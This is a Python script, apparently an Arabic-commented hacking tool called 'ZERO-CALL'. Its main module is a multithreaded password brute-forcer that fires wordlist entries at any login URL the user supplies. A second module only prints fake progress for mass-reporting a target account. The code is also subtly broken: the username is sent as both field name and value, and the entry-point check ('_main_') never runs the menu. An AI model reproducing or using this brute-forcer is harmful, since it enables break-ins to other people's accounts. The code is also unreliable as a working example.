import sys
import time
from concurrent.futures import ThreadPoolExecutor

# -------------------- ⚠ وظيفة التثبيت الذاتي ⚠ --------------------
# هذا الجزء يحاول استيراد المكتبات، وإذا فشل، يطلب من المستخدم تنفيذ أمر التثبيت القسري

try:
    import requests
    from colorama import Fore, Style, init
    
    # تهيئة Colorama لجعل الألوان تعمل
    init(autoreset=True)

except ImportError:
    # 🚨 إذا ظهر هذا الخطأ، فهذا هو الأمر القاطع للتثبيت الذي يجب تنفيذه:
    print("\n" + "\033[91m" + "=============================================")
    print("\033[91m" + "\033[1m" + "[!] خطأ: المكتبات الأساسية (requests, colorama) غير مثبتة!")
    print("\033[93m" + "[!] يرجى تنفيذ الأمر التالي ثم إعادة تشغيل الأداة:")
    print("\033[36m" + "=============================================")
    print("\033[97m" + "    sudo pip3 install requests colorama --break-system-packages")
    print("\033[36m" + "=============================================")
    sys.exit(1)

# -------------------- الألوان والشكل (ZERO-CALL) --------------------
def print_logo():
    print(Fore.RED + "=============================================")
    print(Fore.YELLOW + "            U R GOING TO MAKE A")
    print(Fore.RED + Style.BRIGHT + "            Z E R O - C A L L")
    print(Fore.RED + "=============================================")

def print_menu():
    print_logo()
    print(Fore.CYAN + "[SELECT ANY MODULE !!]")
    print(Fore.GREEN + "[1] Web Login Tester (اختبار كلمات السر)")
    print(Fore.GREEN + "[2] Spam Report Simulator (محاكاة بلاغات)")
    print(Fore.RED + "[3] Exit")
    try:
        choice = input(Fore.YELLOW + ">>> ")
        return choice
    except:
        return '3'

# -------------------- 🛡 وحدة اختبار كلمات السر --------------------

GLOBAL_TARGET_URL = ""
GLOBAL_USERNAME_FIELD = ""
GLOBAL_PASSWORD_FIELD = ""
GLOBAL_SUCCESS_TEXT = ""
GLOBAL_LOCK = False 

def check_password(password):
    """دالة فحص كلمة السر تستخدم للتشغيل المتعدد."""
    global GLOBAL_LOCK
    
    if GLOBAL_LOCK:
        return
        
    password = password.strip()
    
    data = {
        GLOBAL_USERNAME_FIELD: GLOBAL_USERNAME_FIELD, 
        GLOBAL_PASSWORD_FIELD: password    
    }
    
    try:
        response = requests.post(GLOBAL_TARGET_URL, data=data, timeout=5)
        
        if GLOBAL_SUCCESS_TEXT in response.text:
            if not GLOBAL_LOCK:
                GLOBAL_LOCK = True
                print(Fore.GREEN + f"\n[+] Success! Password found:")
                print(Fore.GREEN + f"[+] Username: {GLOBAL_USERNAME_FIELD}")
                print(Fore.GREEN + f"[+] Password: {password}")
                print(Fore.CYAN + "\n[!] Attack finished.")
        else:
            print(Fore.WHITE + f"[-] Failed: Trying password: {password}", end='\r')
            
    except requests.exceptions.RequestException:
        print(Fore.RED + f"[-] Error: Connection failed for {password}", end='\r')
        

def web_login_tester():
    global GLOBAL_TARGET_URL, GLOBAL_USERNAME_FIELD, GLOBAL_PASSWORD_FIELD, GLOBAL_SUCCESS_TEXT, GLOBAL_LOCK
    
    print(Fore.CYAN + "\n--- [ 1 ] Web Login Tester ---")
    
    try:
        GLOBAL_TARGET_URL = input(Fore.YELLOW + "Enter Target Login URL (الرابط): " + Style.RESET_ALL)
        GLOBAL_USERNAME_FIELD = input(Fore.YELLOW + "Enter Username/ID (اليوزر): " + Style.RESET_ALL)
        GLOBAL_PASSWORD_FIELD = input(Fore.YELLOW + "Enter Password Field Name (اسم حقل كلمة السر): " + Style.RESET_ALL)
        GLOBAL_SUCCESS_TEXT = input(Fore.YELLOW + "Enter Success Text (نص النجاح): " + Style.RESET_ALL)
        passlist_file = input(Fore.YELLOW + "Enter Passlist File Path (مسار ملف كلمات السر): " + Style.RESET_ALL)
    except:
        return

    GLOBAL_LOCK = False
    
    try:
        with open(passlist_file, 'r') as f:
            passwords = f.readlines()
            
        with ThreadPoolExecutor(max_workers=30) as executor: 
            executor.map(check_password, passwords)
            
    except FileNotFoundError:
        print(Fore.RED + f"\n[!] Error: File '{passlist_file}' not found.")
    except Exception as e:
        print(Fore.RED + f"\n[!] An unexpected error occurred: {e}")
        
    print(Fore.CYAN + "\n--- End of Tester ---")

# -------------------- 🚨 وحدة محاكاة البلاغات --------------------

def spam_report_simulator():
    print(Fore.CYAN + "\n--- [ 2 ] Spam Report Simulator (وهمي) ---")
    print(Fore.RED + "[!] NOTE: This module only simulates the reporting process for educational purposes.")
    
    try:
        target_id = input(Fore.YELLOW + "Enter Target ID/Username: " + Style.RESET_ALL)
        num_reports = int(input(Fore.YELLOW + "Enter Number of Reports (e.g., 500): " + Style.RESET_ALL))
        report_reason = input(Fore.YELLOW + "Enter Report Reason (e.g., Spam): " + Style.RESET_ALL)
    except ValueError:
        print(Fore.RED + "[!] Invalid input for number of reports (must be a number).")
        return
    except:
        return
    
    print(Fore.MAGENTA + f"\n[*] Starting simulation for {num_reports} reports on {target_id}...")
    
    for i in range(1, num_reports + 1):
        time.sleep(0.005) 
        print(Fore.MAGENTA + f"[*] Report {i}/{num_reports} sent. Target: {target_id}", end='\r')
        
    print(Fore.GREEN + f"\n[+] Simulation complete! {num_reports} reports processed.")
    print(Fore.CYAN + "--- End of Simulator ---")

# -------------------- ⚙ دالة التشغيل الرئيسية --------------------

def main():
    while True:
        choice = print_menu()
        if choice == '1':
            web_login_tester()
        elif choice == '2':
            spam_report_simulator()
        elif choice == '3':
            print(Fore.YELLOW + "\n[!] Exiting ZERO-CALL. Goodbye!")
            sys.exit(0)
        else:
            print(Fore.RED + "[!] Invalid choice. Please try again.")

if __name__ == "_main_":
    main()
